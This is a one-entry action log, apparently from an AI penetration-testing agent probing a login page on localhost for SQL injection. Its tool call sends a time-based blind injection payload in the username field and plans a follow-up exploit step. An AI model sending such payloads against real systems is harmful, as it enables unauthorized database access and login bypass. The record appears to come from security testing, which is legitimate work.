# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 时间盲注测 username 字段确认注入是否存在

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, if delayed 5+ seconds confirms SQL injection exists in username field (login logic separates password check to PHP)","directly_call_identifier":"login_time_based_username_field","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=admin%27%20AND%20SLEEP(5)%23\u0026password=x","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8080/login.php"},"human_readable_thought":"时间盲注测 username 字段确认注入是否存在","next_movements":[{"id":"login_no_filter_exploit","op":"doing"}]}
```

